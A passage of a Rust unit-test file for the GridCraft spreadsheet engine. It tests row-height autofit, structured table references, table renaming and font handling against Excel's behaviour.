    s.execute("file.open", json!({"name": "hidden-wrap.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    let (one_line_h, row4_open_h) = {
        let sh = s.doc().unwrap().wb.active().unwrap();
        let one_line_h = sh.row_height(6);
        assert!(one_line_h < default_h * 1.5, "the control is one line (got {one_line_h})");
        assert_eq!(sh.row_height(1), one_line_h, "hidden column wrapped text measured at stored 250px width stays one line");
        assert!(sh.row_height(2) > default_h * 1.5, "large font in a hidden column still grows the row as in Excel");
        assert!(
            sh.row_height(3) > default_h && sh.row_height(3) < 200.0,
            "visible wrapped cell still grows row 4 normally without hidden column blowing up to 546px (got {})",
            sh.row_height(3)
        );
        assert_eq!(sh.row_height(4), one_line_h, "zero-width column skips wrapping instead of blowing up to 546px");
        (one_line_h, sh.row_height(3))
    };
    // Exercise home.autofitRowHeight independently: set rows 2 and 4 to a custom 60pt height, then autofit.
    s.execute("home.rowHeight", json!({"rows": "2:2", "points": 60.0})).unwrap();
    s.execute("home.rowHeight", json!({"rows": "4:4", "points": 60.0})).unwrap();
    assert!(s.doc().unwrap().wb.active().unwrap().row_height(1) > default_h * 2.0);
    s.execute("home.autofitRowHeight", json!({"rows": "2:2"})).unwrap();
    s.execute("home.autofitRowHeight", json!({"rows": "4:4"})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!(sh.row_height(1), one_line_h, "autofitRowHeight measures hidden column at stored width and shrinks row 2 back to one line");
    assert_eq!(sh.row_height(3), row4_open_h, "autofitRowHeight restores row 4 to its visible wrapped height");
}

#[test] // D — Review Focus 5
fn open_fitting_keeps_hidden_rows_hidden() {
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "hidden.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(Some((20.0, false, true)), true))}))
        .unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    let info = sh.rows.get(&4).unwrap();
    assert!(info.size.is_some_and(|h| h >= 20.0), "hidden row grows or keeps its height, got {:?}", info.size);
    assert!(info.hidden, "fitting a hidden row must not unhide it");
}

#[test] // E — Review Focus 4
fn open_leaves_plain_workbooks_untouched() {
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "plain.xlsx", "base64": crate::io::base64_encode(&big_font_workbook(None, false))})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.rows.get(&0).is_none_or(|i| i.size.is_none()), "11pt default rows get no height entry");
    assert!(sh.rows.values().all(|i| i.size.is_none()), "no row gains a height entry");
}

/// Merged cells never auto-fit their rows, like Excel (issue #1605): a wrapped merged
/// header keeps the default height instead of growing to its column-A wrap width, while an
/// unmerged wrapped cell in the same sheet still fits.
#[test]
fn autofit_skips_merged_cells() {
    let mut s = s();
    s.execute("cell.set", json!({"cell": "A1", "input": "This is a long sentence that should wrap across the merged width of five columns"}))
        .unwrap();
    s.execute("home.mergeCells", json!({"range": "A1:E1"})).unwrap();
    s.execute("home.wrapText", json!({"range": "A1:E1", "on": true})).unwrap();
    s.execute("cell.set", json!({"cell": "A3", "input": "This is a long sentence that should wrap across the merged width of five columns"}))
        .unwrap();
    s.execute("home.wrapText", json!({"range": "A3", "on": true})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert!(sh.rows.get(&0).is_none_or(|i| i.size.is_none()), "merged wrap must not auto-fit row 1, got {:?}", sh.rows.get(&0));
    assert!(sh.rows.get(&2).is_some_and(|i| i.size.is_some_and(|h| h > 15.0)), "unmerged wrap still fits its row");
    // The save writes no height for the merged row.
    let r = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let bytes = crate::io::base64_decode(r["base64"].as_str().unwrap()).unwrap();
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(bytes)).unwrap();
    let mut xml = String::new();
    std::io::Read::read_to_string(&mut zip.by_name("xl/worksheets/sheet1.xml").unwrap(), &mut xml).unwrap();
    let row1 = xml.split("<row").skip(1).map(|r| format!("<row{r}")).find(|r| r.starts_with("<row r=\"1\"")).unwrap();
    assert!(!row1.split('>').next().unwrap().contains("ht="), "merged row 1 must be saved without ht, got {row1}");
    assert!(xml.contains("<mergeCell ref=\"A1:E1\"/>"), "the merge itself is saved");
}

#[test]
fn open_fits_big_font_rows_from_the_font_not_the_sheet_default() {
    // Excel saves a sheet whose rows hold 16pt text with a 21pt (28px) default row height and no
    // `ht` on rows of that height. Those rows already fit their font: they open at about 28px,
    // not scaled up again by 16/11 to 41px.
    let mut wb = gridcraft_model::Workbook::new();
    let big = wb.styles.derive(gridcraft_model::StyleId::DEFAULT, |s| s.font.size = 16.0);
    let sh = wb.sheet_mut(0).unwrap();
    sh.default_row_height = 28.0;
    sh.set_value(CellRef::new(4, 0), Value::text("SANTANDER"));
    sh.set_style(CellRef::new(4, 0), big);
    let bytes = gridcraft_xlsx::write_xlsx(&wb).unwrap();
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "tall-default.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    let sh = s.doc().unwrap().wb.active().unwrap();
    assert_eq!(sh.default_row_height, 28.0);
    let h = sh.row_height(4);
    assert!((28.0..30.0).contains(&h), "a 16pt row on a 28px-default sheet opens at about 28px, got {h}");
}

#[test]
fn tables_and_structured_refs() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Item", "Qty"], ["x", 2], ["y", 5]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3"})).unwrap();
    s.execute("cell.set", json!({"cell": "D1", "input": "=SUM(Table1[Qty])"})).unwrap();
    assert_eq!(v(&s, "D1"), Value::Number(7.0));
    s.execute("table.totalRow", json!({"on": true, "table": "Table1"})).unwrap();
    assert_eq!(v(&s, "B4"), Value::Number(7.0));
}

fn structured_ref_session() -> Session {
    structured_ref_session_from(s())
}

fn structured_ref_session_from(mut s: Session) -> Session {
    s.execute("sheet.rename", json!({"name": "Data"})).unwrap();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Item", "Qty", "Double"], ["a", 3], ["b", 4], ["c", 5], ["d", 6]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:C5", "hasHeaders": true})).unwrap();
    s.execute("table.rename", json!({"table": "Table1", "name": "Sales"})).unwrap();
    s.execute("table.totalRow", json!({"table": "Sales", "on": true})).unwrap();
    s
}

#[test]
fn x36_sheet_qualified_structured_ref_entry() {
    let mut s = structured_ref_session();
    s.execute("cell.set", json!({"cell": "H4", "input": "=SUM(Data!Sales[Qty])"})).unwrap();
    let get = |s: &mut Session, c| s.execute("cell.get", json!({"cell": c})).unwrap();
    assert_eq!(get(&mut s, "H4")["formula"], "=SUM(Sales[Qty])");
    assert_eq!(v(&s, "H4"), Value::Number(18.0));
    assert_eq!(s.execute("formulas.evaluate", json!({"formula": "=SUM([0]Data!Sales[Qty])"})).unwrap(), 18.0);

    s.execute("sheet.rename", json!({"name": "O'Brien Data"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Report"})).unwrap();
    s.execute("cell.set", json!({"sheet": "Report", "cell": "H5", "input": "=SUM('o''brien data'!Sales[Qty])"})).unwrap();
    let report = s.execute("cell.get", json!({"sheet": "Report", "cell": "H5"})).unwrap();
    assert_eq!(report["formula"], "=SUM(Sales[Qty])");
    assert_eq!(report["value"], 18.0);
    for input in [
        "=SUM(Report!Sales[Qty])",
        "=SUM(Missing!Sales[Qty])",
        "=SUM(Report!MissingTable[Qty])",
        "=SUM('[1]O''Brien Data'!Sales[Qty])",
        "=SUM('Report:O''Brien Data'!Sales[Qty])",
    ] {
        assert!(s.execute("cell.set", json!({"sheet": "Report", "cell": "H5", "input": input})).is_err(), "{input}");
    }
    assert_eq!(s.execute("cell.get", json!({"sheet": "Report", "cell": "H5"})).unwrap(), report);
}

#[test]
fn x36_structured_ref_display_leaves_xlsx_formulas_qualified() {
    let mut s = structured_ref_session();
    for (addr, input) in [("B6", "=SUBTOTAL(109,Sales[Qty])"), ("C2", "=Sales[[#This Row],[Qty]]*2"), ("H4", "=SUM(Sales[Qty])")] {
        s.execute("cell.set", json!({"cell": addr, "input": input})).unwrap();
    }
    let assert_display = |s: &mut Session| {
        for (addr, formula, value) in [("B6", "=SUBTOTAL(109,[Qty])", 18.0), ("C2", "=[@Qty]*2", 6.0), ("H4", "=SUM(Sales[Qty])", 18.0)] {
            let result = s.execute("cell.get", json!({"sheet": "Data", "cell": addr})).unwrap();
            assert_eq!(result["formula"], formula, "{addr}");
            assert_eq!(result["input"], formula, "{addr}");
            assert_eq!(result["value"], value, "{addr}");
            let read = s.execute("sheet.read", json!({"sheet": "Data", "range": addr, "formulas": true})).unwrap();
            assert_eq!(read["values"][0][0], formula, "{addr}");
        }
    };
    let bytes = gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap();
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(&bytes)).unwrap();
    let mut xml = String::new();
    std::io::Read::read_to_string(&mut zip.by_name("xl/worksheets/sheet1.xml").unwrap(), &mut xml).unwrap();
    assert!(xml.contains(">SUBTOTAL(109,Sales[Qty])</f>"), "{xml}");
    assert!(xml.contains(">Sales[[#This Row],[Qty]]*2</f>"), "{xml}");
    s.execute("file.open", json!({"name": "synthetic.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    assert_display(&mut s);

    // Re-enter the exact readback, including the totals-row form.
    for (addr, input) in [("B6", "=SUBTOTAL(109,[Qty])"), ("C2", "=[@Qty]*2")] {
        s.execute("cell.set", json!({"cell": addr, "input": input})).unwrap();
    }
    assert_display(&mut s);
}

#[test]
fn x36_display_elides_only_references_to_the_containing_table() {
    let mut s = structured_ref_session();
    s.execute("range.setValues", json!({"range": "J1", "values": [["Qty"], [2], [3]]})).unwrap();
    s.execute("insert.table", json!({"range": "J1:J3", "hasHeaders": true})).unwrap();
    s.execute("cell.set", json!({"cell": "C2", "input": "=sAlEs[@Qty]+SUM(Table1[Qty])+LEN(\"Sales[Qty]\")"})).unwrap();
    let result = s.execute("cell.get", json!({"cell": "C2"})).unwrap();
    assert_eq!(result["formula"], "=[@Qty]+SUM(Table1[Qty])+LEN(\"Sales[Qty]\")");
    assert_eq!(result["value"], 18.0);

    // A right operand that would start with a bare `[` keeps its table name: entered, the
    // bracket would attach to the word before the intersection space.
    s.execute("cell.set", json!({"cell": "C2", "input": "=SUM($B$2:$B$3 Sales[Qty])"})).unwrap();
    let result = s.execute("cell.get", json!({"cell": "C2"})).unwrap();
    assert_eq!(result["formula"], "=SUM($B$2:$B$3 Sales[Qty])");
    assert_eq!(result["value"], 7.0);
}

#[test]
fn x36_shown_formula_reenters_to_the_stored_formula() {
    let mut s = structured_ref_session();
    let stored = |s: &Session, a: &str| {
        s.doc().unwrap().wb.sheet(0).unwrap().cell(CellRef::parse(a).unwrap()).and_then(|c| c.formula.as_ref()).map(|f| f.text().into_owned())
    };
    for input in [
        "=Sales[@Qty]*2",
        "=COUNTA(Sales[@])",
        "=COUNTA(Sales[[#Headers],[Qty]])",
        "=COUNTA(Sales[#All])",
        "=COUNTA(Sales[])",
        "=COUNTA(Sales[[Item]:[Qty]])",
        "=SUM(Sales[[#Data],[#Totals],[Qty]])",
        "=@Sales[Qty]",
        "=SUM(Sales[Qty] Sales[@])",
        "=LET(x,Sales[Qty],SUM(x))",
        "=SUM(B2:Sales[Qty])",
    ] {
        s.execute("cell.set", json!({"cell": "C3", "input": input})).unwrap();
        let (before, value) = (stored(&s, "C3"), v(&s, "C3"));
        let shown = s.execute("cell.get", json!({"cell": "C3"})).unwrap()["formula"].clone();
        assert_ne!(shown, input, "{input} is shown without its table");
        s.execute("cell.set", json!({"cell": "C3", "input": shown})).unwrap();
        assert_eq!(stored(&s, "C3"), before, "{input} shown as {shown}");
        assert_eq!(v(&s, "C3"), value, "{input}");
    }

    // The total formula as the formula bar shows it, confirmed again: still saved with its table
    // name, and still that table's total once cut out of the table.
    s.execute("cell.set", json!({"cell": "B6", "input": "=SUBTOTAL(109,[Qty])"})).unwrap();
    assert_eq!(stored(&s, "B6").as_deref(), Some("SUBTOTAL(109,Sales[Qty])"));
    let bytes = gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap();
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(&bytes)).unwrap();
    let mut xml = String::new();
    std::io::Read::read_to_string(&mut zip.by_name("xl/worksheets/sheet1.xml").unwrap(), &mut xml).unwrap();
    assert!(xml.contains(">SUBTOTAL(109,Sales[Qty])</f>"), "{xml}");
    s.execute("edit.cut", json!({"range": "B6"})).unwrap();
    s.execute("selection.set", json!({"range": "H10"})).unwrap();
    s.execute("edit.paste", json!({})).unwrap();
    assert_eq!(v(&s, "H10"), Value::Number(18.0));
}

#[test]
fn x36_range_fill_binds_each_destination_and_follows_table_rename() {
    let mut s = structured_ref_session();
    s.execute("range.setValues", json!({"range": "E1", "values": [["Qty", "Double"], [10], [20]]})).unwrap();
    s.execute("insert.table", json!({"range": "E1:F3", "hasHeaders": true})).unwrap();
    s.execute("range.fill", json!({"range": "C2,F2", "input": "=SUM([@Qty])*2"})).unwrap();
    assert_eq!(v(&s, "C2"), Value::Number(6.0));
    assert_eq!(v(&s, "F2"), Value::Number(20.0));
    s.execute("table.rename", json!({"table": "Sales", "name": "Orders"})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    for (address, expected) in [("C2", "SUM(Orders[@Qty])*2"), ("F2", "SUM(Table1[@Qty])*2")] {
        assert_eq!(sh.cell(CellRef::parse(address).unwrap()).unwrap().formula.as_ref().unwrap().text(), expected);
    }
}

/// Excel for Mac 16.115 refused `=SUM([Qty])` written outside the table (action-probe Batch 5,
/// `x36-short-structured-refs`, F2 stayed empty) and entered `=[@Qty]*2` and
/// `=SUBTOTAL(109,[Qty])` in the table as typed.
#[test]
fn x46_typed_bare_structured_ref_is_refused_outside_every_table() {
    let mut s = structured_ref_session();
    s.execute("cell.set", json!({"cell": "H2", "input": "7"})).unwrap();
    // Use a clean document and retain its workbook identity so a leaked style, cell,
    // or recalculation write cannot hide behind equality of the four sampled cells.
    let doc = s.doc_mut().unwrap();
    doc.saved = doc.wb.clone();
    let (revision, recalc) = (doc.revision, doc.calc.last_recalc_cells);
    let stored = |s: &Session, a: &str| s.doc().unwrap().wb.sheet(0).unwrap().cell(CellRef::parse(a).unwrap()).cloned();
    let before = |s: &Session| (stored(s, "H2"), stored(s, "F2"), stored(s, "C2"), stored(s, "D2"));
    let (cells, undo) = (before(&s), s.doc().unwrap().undo.len());
    let refused = |s: &mut Session, cmd: &str, p: Json| {
        let e = s.execute(cmd, p.clone()).expect_err(&format!("{cmd} {p}"));
        assert!(e.to_string().starts_with("There's a problem with this formula:"), "{cmd} {p}: {e}");
        e.to_string()
    };
    let msg = refused(&mut s, "cell.set", json!({"cell": "F2", "input": "=SUM([Qty])"}));
    assert!(msg.contains("[Qty] has no table name"), "{msg}");
    for input in ["=SUM([Qty])", "=[@Qty]*2", "=COUNTA([[#Headers],[Qty]])", "=SUM(Sales[Qty])+SUM([Qty])", "+SUM([Qty])"] {
        refused(&mut s, "cell.set", json!({"cell": "H2", "input": input}));
        refused(&mut s, "cell.set", json!({"cell": "H2", "input": input, "array": true}));
        refused(&mut s, "range.setValues", json!({"range": "H2", "values": [[input]]}));
        // Without parsing, only `=` starts a formula: `+SUM([Qty])` is stored as text.
        if input.starts_with('=') {
            refused(&mut s, "range.setValues", json!({"range": "H2", "values": [[input]], "parse": false}));
        }
        refused(&mut s, "range.fill", json!({"range": "H2:H3", "input": input}));
        // GridCraft choice, unmeasured in Excel: a fill crossing the table boundary
        // refuses the cells inside it too.
        refused(&mut s, "range.fill", json!({"range": "C2:D2", "input": input}));
    }
    // A multi-cell write refuses all of it, not just the cell outside the table.
    refused(&mut s, "range.setValues", json!({"range": "C2", "values": [["=[@Qty]*2", "=SUM([Qty])"]]}));
    refused(&mut s, "range.setValues", json!({"range": "F2", "values": [["1/2/2026", "=SUM([Qty])"]], "parse": true}));
    let doc = s.doc().unwrap();
    assert!(!doc.is_dirty(), "refusal must not publish any workbook or style changes");
    assert_eq!(doc.revision, revision, "refusal must not advance the workbook revision");
    assert_eq!(doc.calc.last_recalc_cells, recalc, "refusal must not run recalculation");
    assert!(before(&s) == cells, "a refused formula leaves every cell as it was");
    assert_eq!(s.doc().unwrap().undo.len(), undo, "a refused formula leaves no undo step");

    // In the table the same short forms still bind to it, as Excel entered them.
    s.execute("cell.set", json!({"cell": "C2", "input": "=[@Qty]*2"})).unwrap();
    s.execute("range.setValues", json!({"range": "C3", "values": [["=[@Qty]*2"]]})).unwrap();
    s.execute("cell.set", json!({"cell": "B6", "input": "=SUBTOTAL(109,[Qty])"})).unwrap();
    for (addr, formula, value) in [("C2", "=[@Qty]*2", 6.0), ("C3", "=[@Qty]*2", 8.0), ("B6", "=SUBTOTAL(109,[Qty])", 18.0)] {
        let got = s.execute("cell.get", json!({"cell": addr})).unwrap();
        assert_eq!((got["formula"].clone(), got["value"].clone()), (json!(formula), json!(value)), "{addr}");
    }
    // Named, the table can be used from anywhere.
    s.execute("cell.set", json!({"cell": "F2", "input": "=SUM(Sales[Qty])"})).unwrap();
    assert_eq!(v(&s, "F2"), Value::Number(18.0));
    let shown = s.execute("cell.get", json!({"cell": "F2"})).unwrap()["formula"].clone();
    assert_eq!(shown, "=SUM(Sales[Qty])");
    s.execute("cell.set", json!({"cell": "F2", "input": shown})).unwrap();
    assert_eq!(v(&s, "F2"), Value::Number(18.0));

    // Unmeasured routes keep entering it as written: pasted text.
    s.execute("edit.paste", json!({"at": "H4", "text": "=SUM([Qty])"})).unwrap();
    assert_eq!(stored(&s, "H4").and_then(|c| c.formula).map(|f| f.text().into_owned()).as_deref(), Some("SUM([Qty])"));
}

#[test]
fn x46_multicell_autosum_validates_the_generated_formula_at_each_destination() {
    let mut inside = structured_ref_session();
    // The total lands at B4, inside Sales.
    inside.execute("formulas.autoSum", json!({"range": "B2:B3", "function": "SUM([#Headers])+SUM"})).unwrap();
    assert_eq!(inside.execute("cell.get", json!({"cell": "B4"})).unwrap()["formula"], "=SUM([#Headers])+SUM(B2:B3)");
    assert_eq!(v(&inside, "B4"), Value::Number(7.0));

    // Put the adjacent value in place before creating Sales; typing it next to Sales grows the table.
    let mut s = s();
    s.execute("cell.set", json!({"cell": "D2", "input": "7"})).unwrap();
    let mut s = structured_ref_session_from(s);
    let before = s.doc().unwrap().wb.clone();
    let undo = s.doc().unwrap().undo.len();
    // The first total is C3 (inside) and the second is D3 (outside).
    let err = s.execute("formulas.autoSum", json!({"range": "C2:D3", "function": "COUNT([#Headers])+SUM"})).unwrap_err();
    assert!(err.to_string().contains("[#Headers] has no table name"), "{err}");
    assert!(std::sync::Arc::ptr_eq(&before, &s.doc().unwrap().wb));
    assert_eq!(s.doc().unwrap().undo.len(), undo);
    s.execute("formulas.autoSum", json!({"range": "C2:D3", "function": "SUM(Sales[Qty])+SUM"})).unwrap();
    assert_eq!(v(&s, "D3"), Value::Number(25.0));
}

/// Integration X51 (X42 × X46): typed entry applies both rules to one formula. A `_xludf.`
/// call takes the casing of the name visible from the cell's sheet, a sheet-level name before
/// the workbook one (X42); its short structured reference binds to the table it is typed in,
/// and outside every table the formula is refused (X46).
#[test]
fn typed_name_call_with_a_bare_structured_ref_binds_or_is_refused() {
    let mut s = structured_ref_session();
    s.execute("formulas.defineName", json!({"name": "VStack", "refersTo": "=LAMBDA(x,SUM(x)*10)"})).unwrap();
    s.execute("formulas.defineName", json!({"name": "vSTACK", "scope": "Data", "refersTo": "=LAMBDA(x,SUM(x)*100)"})).unwrap();
    let undo = s.doc().unwrap().undo.len();
    let err = s.execute("cell.set", json!({"cell": "H2", "input": "=_xludf.vstack([Qty])"})).unwrap_err();
    assert!(err.to_string().contains("[Qty] has no table name"), "{err}");
    assert_eq!(s.doc().unwrap().undo.len(), undo);

    s.execute("cell.set", json!({"cell": "H2", "input": "=_xludf.vstack(Sales[Qty])"})).unwrap();
    s.execute("cell.set", json!({"cell": "C2", "input": "=_xludf.vstack([@Qty])"})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    let text = |a: &str| sh.cell(CellRef::parse(a).unwrap()).and_then(|c| c.formula.as_ref()).map(|f| f.text().into_owned());
    assert_eq!(text("H2").as_deref(), Some("_xludf.vSTACK(Sales[Qty])"));
    assert_eq!(text("C2").as_deref(), Some("_xludf.vSTACK(Sales[@Qty])"));
    assert_eq!(v(&s, "H2"), Value::Number(1800.0));
    assert_eq!(v(&s, "C2"), Value::Number(300.0));
}

#[test]
fn x46_only_table_less_structured_references_trigger_the_table_name_error() {
    let mut s = structured_ref_session();
    for input in ["=IF(TRUE,SUM([Qty]),0)", "=[#This Row]", "=[@[Qty]]", "=[A']B]", "=SUM([Qty]:[Price])"] {
        let err = s.execute("cell.set", json!({"cell": "F2", "input": input})).unwrap_err();
        assert!(err.to_string().contains("has no table name"), "{input}: {err}");
    }
    // Cell entry is A1-only; these forms remain subject to the existing parser and link rules.
    for input in ["={[Qty]}", "=[Book1]Sheet1!A1", "='Data[old]'!A1", "=R[1]C[1]"] {
        let err = s.execute("cell.set", json!({"cell": "F2", "input": input})).unwrap_err();
        assert!(!err.to_string().contains("has no table name"), "{input}: {err}");
    }
    std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb).external_books = vec![gridcraft_model::ExternalBook::default()].into();
    for input in ["=[1]Sheet1!A1", "=\"[Qty]\"", "={\"[Qty]\"}", "=Sales[Qty]"] {
        s.execute("cell.set", json!({"cell": "F2", "input": input})).unwrap();
        assert_eq!(s.execute("cell.get", json!({"cell": "F2"})).unwrap()["formula"], input);
    }
}

#[test]
fn x46_damaged_duplicate_table_names_do_not_bind_to_the_wrong_table() {
    let mut s = structured_ref_session();
    s.execute("range.setValues", json!({"range": "E1", "values": [["Qty", "Double"], [10], [20]]})).unwrap();
    s.execute("insert.table", json!({"range": "E1:F3", "hasHeaders": true})).unwrap();
    let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
    wb.sheet_mut(0).unwrap().tables[1].name = "Sales".into();
    let err = s.execute("cell.set", json!({"cell": "F2", "input": "=[@Qty]*2"})).unwrap_err();
    assert!(err.to_string().contains("has no table name"), "{err}");
    s.execute("cell.set", json!({"cell": "C2", "input": "=[@Qty]*2"})).unwrap();
    assert_eq!(v(&s, "C2"), Value::Number(6.0));
}

/// Opening a file is not typing: a table-less structured reference saved outside every table
/// (unmeasured in Excel) is read as written, and the workbook keeps it on saving.
#[test]
fn x46_imported_bare_structured_ref_outside_a_table_is_kept() {
    let s = structured_ref_session();
    let mut wb = (*s.doc().unwrap().wb).clone();
    wb.sheet_mut(0).unwrap().set_cell(CellRef::parse("H2").unwrap(), gridcraft_model::Cell::formula(gridcraft_model::Formula::new("=SUM([Qty])")));
    let bytes = gridcraft_xlsx::write_xlsx(&wb).unwrap();
    let mut s = Session::new();
    s.execute("file.open", json!({"name": "bare.xlsx", "base64": crate::io::base64_encode(&bytes)})).unwrap();
    let sh = s.doc().unwrap().wb.sheet(0).unwrap();
    assert_eq!(sh.cell(CellRef::parse("H2").unwrap()).and_then(|c| c.formula.as_ref()).map(|f| f.text().into_owned()).as_deref(), Some("SUM([Qty])"));
    assert_eq!(v(&s, "H2"), Value::Error(gridcraft_core::CellError::Ref));
    s.execute("cell.set", json!({"cell": "H3", "input": "=40+2"})).unwrap();
    assert_eq!(v(&s, "H3"), Value::Number(42.0));
    assert_eq!(v(&s, "H2"), Value::Error(gridcraft_core::CellError::Ref));
    let bytes = gridcraft_xlsx::write_xlsx(&s.doc().unwrap().wb).unwrap();
    let mut zip = zip::ZipArchive::new(std::io::Cursor::new(&bytes)).unwrap();
    let mut xml = String::new();
    std::io::Read::read_to_string(&mut zip.by_name("xl/worksheets/sheet1.xml").unwrap(), &mut xml).unwrap();
    assert!(xml.contains(">SUM([Qty])</f>"), "{xml}");
}

#[test]
fn structured_refs_to_columns_with_edge_spaces() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Item", "Qty "], ["a", 2], ["b", 3]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3", "hasHeaders": true})).unwrap();
    s.execute("table.totalRow", json!({"on": true, "table": "Table1"})).unwrap();
    assert_eq!(v(&s, "B4"), Value::Number(5.0));
    for (cell, input) in [
        ("F1", "=SUM(Table1[Qty ])"),
        ("F2", "=Table1[[#Totals],[Qty ]]"),
        ("F3", "=SUBTOTAL(109,Table1[Qty ])"),
        ("F4", "=SUM(Table1[[Qty ]])"),
        ("F5", "=SUM(Table1[Qty])"),
        ("C2", "=Table1[@[Qty ]]*10"),
    ] {
        s.execute("cell.set", json!({"cell": cell, "input": input})).unwrap();
    }
    let n = Value::Number;
    assert_eq!([v(&s, "F1"), v(&s, "F2"), v(&s, "F3"), v(&s, "F4")], [n(5.0), n(5.0), n(5.0), n(5.0)]);
    assert_eq!(v(&s, "F5"), Value::Error(gridcraft_core::CellError::Ref));
    assert_eq!(v(&s, "C2"), n(20.0));
    assert_eq!(s.execute("cell.get", json!({"cell": "F3"})).unwrap()["formula"], "=SUBTOTAL(109,Table1[[Qty ]])");

    let r = s.execute("file.saveBytes", json!({"format": "xlsx"})).unwrap();
    let b64 = r["base64"].as_str().unwrap().to_string();
    s.execute("file.open", json!({"name": "x.xlsx", "base64": b64})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "F3"})).unwrap()["formula"], "=SUBTOTAL(109,Table1[[Qty ]])");
    assert_eq!([v(&s, "F1"), v(&s, "F2"), v(&s, "F3")], [n(5.0), n(5.0), n(5.0)]);
}

#[test]
fn changing_the_font_name_drops_the_old_fonts_charset_and_family() {
    let mut s = s();
    {
        let wb = std::sync::Arc::make_mut(&mut s.doc_mut().unwrap().wb);
        let arabic = wb.styles.derive(gridcraft_model::StyleId::DEFAULT, |st| {
            st.font.name = "Traditional Arabic".into();
            st.font.charset = Some(178);
            st.font.family = Some(1);
        });
        wb.sheet_mut(0).unwrap().set_style(CellRef::parse("A1").unwrap(), arabic);
    }
    s.execute("home.fontName", json!({"range": "A1", "name": "Arial"})).unwrap();
    let d = s.doc().unwrap();
    let font = &d.wb.styles.get(d.wb.active().unwrap().style_id(CellRef::parse("A1").unwrap())).font;
    assert_eq!((font.name.as_str(), font.charset, font.family), ("Arial", None, None));
}

#[test]
fn table_rename_keeps_a_defined_name_with_the_same_name() -> Result<(), Box<dyn std::error::Error>> {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Qty"], [7]]})).unwrap();
    s.execute("cell.set", json!({"cell": "D1", "input": "100"})).unwrap();
    s.execute("insert.table", json!({"range": "A1:A2", "header": true, "name": "Data"})).unwrap();
    // A malformed in-memory workbook can still contain a collision; the name command now rejects it.
    std::sync::Arc::make_mut(&mut s.doc_mut()?.wb).names.push(gridcraft_model::DefinedName {
        name: "Data".into(),
        scope: None,
        formula: "Sheet1!$D$1".into(),
        comment: String::new(),
        hidden: false,
        uid: Default::default(),
        legacy_grid: false,
    });
    s.execute("cell.set", json!({"cell": "E1", "input": "=Data"})).unwrap();
    s.execute("cell.set", json!({"cell": "F1", "input": "=SUM(Data[Qty])"})).unwrap();
    s.execute("table.rename", json!({"table": "Data", "name": "Later"})).unwrap();
    assert_eq!(s.execute("cell.get", json!({"cell": "E1"})).unwrap()["formula"], "=Data");
    assert_eq!(s.execute("cell.get", json!({"cell": "F1"})).unwrap()["formula"], "=SUM(Later[Qty])");
    assert_eq!((v(&s, "E1"), v(&s, "F1")), (Value::Number(100.0), Value::Number(7.0)));
    Ok(())
}

/// A workbook name that reads a same-named workbook name keeps reading it when the table is renamed.
#[test]
fn table_rename_keeps_a_workbook_name_reading_a_same_named_name() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Qty"], [7]]})).unwrap();
    s.execute("cell.set", json!({"cell": "D1", "input": "100"})).unwrap();
    s.execute("insert.table", json!({"range": "A1:A2", "header": true, "name": "Data"})).unwrap();
    seed_name(&mut s, "Data", None, "Sheet1!$D$1");
    s.execute("formulas.defineName", json!({"name": "Twice", "refersTo": "=Data*2"})).unwrap();
    s.execute("table.rename", json!({"table": "Data", "name": "Later"})).unwrap();
    let twice = s.doc().unwrap().wb.names.iter().find(|n| n.name == "Twice").map(|n| n.formula.clone());
    assert_eq!(twice.as_deref(), Some("Data*2"));
}

#[test]
fn table_names_are_limited_to_255_characters() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Qty"], [7]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:A2", "header": true, "name": "Original"})).unwrap();

    let name_255 = "ع".repeat(255);
    s.execute("table.rename", json!({"table": "Original", "name": name_255})).unwrap();
    assert!(s.doc().unwrap().wb.table(&"ع".repeat(255)).is_some());

    let name_256 = "ع".repeat(256);
    let error = s.execute("table.rename", json!({"table": &"ع".repeat(255), "name": name_256})).unwrap_err();
    assert!(error.to_string().contains("not valid"), "{error}");
    assert!(s.doc().unwrap().wb.table(&"ع".repeat(255)).is_some());

    let name_200 = "ع".repeat(200);
    s.execute("table.rename", json!({"table": &"ع".repeat(255), "name": name_200})).unwrap();
    assert!(s.doc().unwrap().wb.table(&"ع".repeat(200)).is_some());
}

#[test]
fn slicer_finds_a_named_table_on_another_sheet() {
    let mut s = s();
    s.execute("range.setValues", json!({"range": "A1", "values": [["Region", "Qty"], ["East", 2], ["West", 5]]})).unwrap();
    s.execute("insert.table", json!({"range": "A1:B3", "name": "Sales"})).unwrap();
    s.execute("home.insertSheet", json!({"name": "Report"})).unwrap();
    let report = s.doc().unwrap().wb.sheet_index("Report").unwrap();
